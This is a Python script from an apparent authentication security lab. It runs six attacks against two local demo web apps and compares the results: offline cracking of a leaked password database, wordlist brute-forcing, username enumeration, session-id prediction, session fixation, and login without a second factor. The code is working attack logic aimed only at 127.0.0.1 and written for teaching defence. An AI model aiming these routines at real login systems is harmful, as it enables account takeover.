"""
attack.py - the threat scenario. Runs six classic attacks on an
authentication system against BOTH apps and reports what happened.

    python attack.py                  # attack both apps
    python attack.py --target insecure
    python attack.py --target secure

Attacks (all from Lecture 6 "Authentication"):
  1. Offline password cracking after a database leak
  2. Online brute-force / password guessing
  3. Username enumeration (discovering valid accounts)
  4. Session-id prediction
  5. Session fixation
  6. Reaching the members area with a stolen password (no second factor)

Lab use only. Only ever runs against the two local apps (127.0.0.1).
"""

import argparse
import sqlite3
import sys

import requests
from werkzeug.security import check_password_hash

import totp
from db_setup import USERS, insecure_db_path, secure_db_path

TARGETS = {"insecure": "http://127.0.0.1:5001", "secure": "http://127.0.0.1:5002"}
DB_PATHS = {"insecure": insecure_db_path, "secure": secure_db_path}
PASSWORD = dict((u, p) for u, p, _ in USERS)   # the real passwords (lab only)
TIMEOUT = 5

# A small "common passwords" wordlist. The correct weak password
# (password123) is placed deep in the list on purpose, so the lockout on
# the secure app triggers before it would ever be reached.
WORDLIST = ["123456", "qwerty", "letmein", "admin", "welcome",
            "iloveyou", "football", "monkey", "password123"]


def post_login(base, username, password, sid=None):
    """POST the password step. Returns (response, new_sid)."""
    cookies = {"sid": sid} if sid else {}
    r = requests.post(f"{base}/login",
                      data={"username": username, "password": password},
                      cookies=cookies, allow_redirects=False, timeout=TIMEOUT)
    return r, r.cookies.get("sid")


def reached_members(base, sid):
    """True if the cookie sid can open the members area directly."""
    r = requests.get(f"{base}/members", cookies={"sid": sid},
                     allow_redirects=False, timeout=TIMEOUT)
    return r.status_code == 200 and "Members area" in r.text


# --------------------------------------------------------------- attacks
def attack_offline_crack(name):
    """Open the leaked DB file directly and try to recover passwords."""
    conn = sqlite3.connect(DB_PATHS[name]())
    conn.row_factory = sqlite3.Row
    if name == "insecure":
        rows = conn.execute("SELECT username, password FROM users").fetchall()
        leaked = ", ".join(f"{r['username']}={r['password']}" for r in rows)
        return True, f"Read {len(rows)} passwords straight from the file: {leaked}"
    # secure: only hashes. Try the wordlist against each hash.
    rows = conn.execute("SELECT username, password_hash FROM users").fetchall()
    cracked = []
    for r in rows:
        for guess in WORDLIST:
            if check_password_hash(r["password_hash"], guess):
                cracked.append(f"{r['username']}={guess}")
                break
    if cracked:
        return True, (f"Only the weak password cracked: {', '.join(cracked)} "
                      f"(the strong ones resisted the wordlist)")
    return False, "No passwords recovered from the hashes with the wordlist"


def attack_brute_force(name):
    """Guess sara's password online, as fast as the app allows."""
    base, user = TARGETS[name], "sara"
    for i, guess in enumerate(WORDLIST, 1):
        r, _ = post_login(base, user, guess)
        if r.status_code == 302 and "/members" in r.headers.get("Location", "") \
           or (r.status_code == 302 and "/mfa" in r.headers.get("Location", "")):
            return True, f"Password found after {i} tries: {user}={guess}"
        if "Too many attempts" in r.text:
            return False, f"Locked out after {i} tries; password never found"
    return False, "Password not found in the wordlist"


def attack_enumeration(name):
    """Does the app reveal which usernames are valid?"""
    base = TARGETS[name]
    bad_user, _ = post_login(base, "ghost_user_xyz", "whatever")
    bad_pass, _ = post_login(base, "omar", "definitely-wrong")
    same = bad_user.text == bad_pass.text
    if same:
        return False, "Same message for unknown user and wrong password - no leak"
    return True, "Different messages reveal which usernames exist"


def attack_session_prediction(name):
    """Collect two real session ids and judge if they are guessable."""
    base = TARGETS[name]
    _, s1 = post_login(base, "ahmed", PASSWORD["ahmed"])
    _, s2 = post_login(base, "omar", PASSWORD["omar"])
    if not s1 or not s2:
        return False, "No session cookie issued"
    short = len(s1) <= 4 and s1.isdigit() and s2.isdigit()
    if short:
        nxt = int(s2) + 1
        return True, (f"Session ids are counters ({s1}, {s2}); next is "
                      f"predictable (~{nxt}) and can be hijacked")
    return False, f"Session ids are long and random (e.g. {s1[:10]}...)"


def attack_session_fixation(name):
    """Fix a session id before login, then try to ride it afterwards."""
    base = TARGETS[name]
    evil_sid = "evil-fixed-session-id"
    # Victim logs in while the attacker-chosen cookie is present.
    post_login(base, "ahmed", PASSWORD["ahmed"], sid=evil_sid)
    if reached_members(base, evil_sid):
        return True, "The pre-set session id became valid after login (fixation works)"
    return False, "The pre-set id was rejected; a fresh id was issued on login"


def attack_stolen_password(name):
    """With the correct password, can we reach members with no second factor?"""
    base = TARGETS[name]
    r, sid = post_login(base, "ahmed", PASSWORD["ahmed"])
    if sid and reached_members(base, sid):
        return True, "Password alone opened the members area (no second factor)"
    loc = r.headers.get("Location", "")
    if "/mfa" in loc:
        return False, "Password accepted but members area needs the MFA code too"
    return False, "Could not reach members with the password alone"


ATTACKS = [
    ("1. Offline cracking after DB leak", attack_offline_crack),
    ("2. Online brute-force (sara)", attack_brute_force),
    ("3. Username enumeration", attack_enumeration),
    ("4. Session-id prediction", attack_session_prediction),
    ("5. Session fixation", attack_session_fixation),
    ("6. Stolen password, no 2FA", attack_stolen_password),
]


def legit_login_works(name):
    """Prove a real user can still log in fully (incl. MFA on secure)."""
    base = TARGETS[name]
    r, sid = post_login(base, "ahmed", PASSWORD["ahmed"])
    if name == "insecure":
        return bool(sid) and reached_members(base, sid)
    # secure: complete the TOTP step using ahmed's own secret.
    conn = sqlite3.connect(secure_db_path()); conn.row_factory = sqlite3.Row
    secret = conn.execute(
        "SELECT totp_secret FROM users WHERE username='ahmed'").fetchone()["totp_secret"]
    requests.post(f"{base}/mfa", data={"code": totp.now_code(secret)},
                  cookies={"sid": sid}, allow_redirects=False, timeout=TIMEOUT)
    return reached_members(base, sid)


def run(name):
    base = TARGETS[name]
    print("=" * 76)
    print(f" Target: {name.upper()} app  ({base})")
    print("=" * 76)
    try:
        requests.get(base, timeout=TIMEOUT)
    except requests.ConnectionError:
        print(f" Not reachable. Start it:  python {name}_app.py\n")
        return
    worked = 0
    for title, func in ATTACKS:
        ok, evidence = func(name)
        worked += ok
        print(f" {title:<38} {'ATTACK WORKED' if ok else 'BLOCKED':<14}")
        print(f"     -> {evidence}")
    print(f" [+] Legitimate login for 'ahmed' still works: "
          f"{'YES' if legit_login_works(name) else 'NO'}")
    print("-" * 76)
    print(f" Result: {worked}/{len(ATTACKS)} attacks succeeded against the {name} app\n")


def main():
    ap = argparse.ArgumentParser(description="Authentication lab attack script")
    ap.add_argument("--target", choices=["insecure", "secure", "both"], default="both")
    a = ap.parse_args()
    for name in (["insecure", "secure"] if a.target == "both" else [a.target]):
        run(name)


if __name__ == "__main__":
    sys.exit(main())
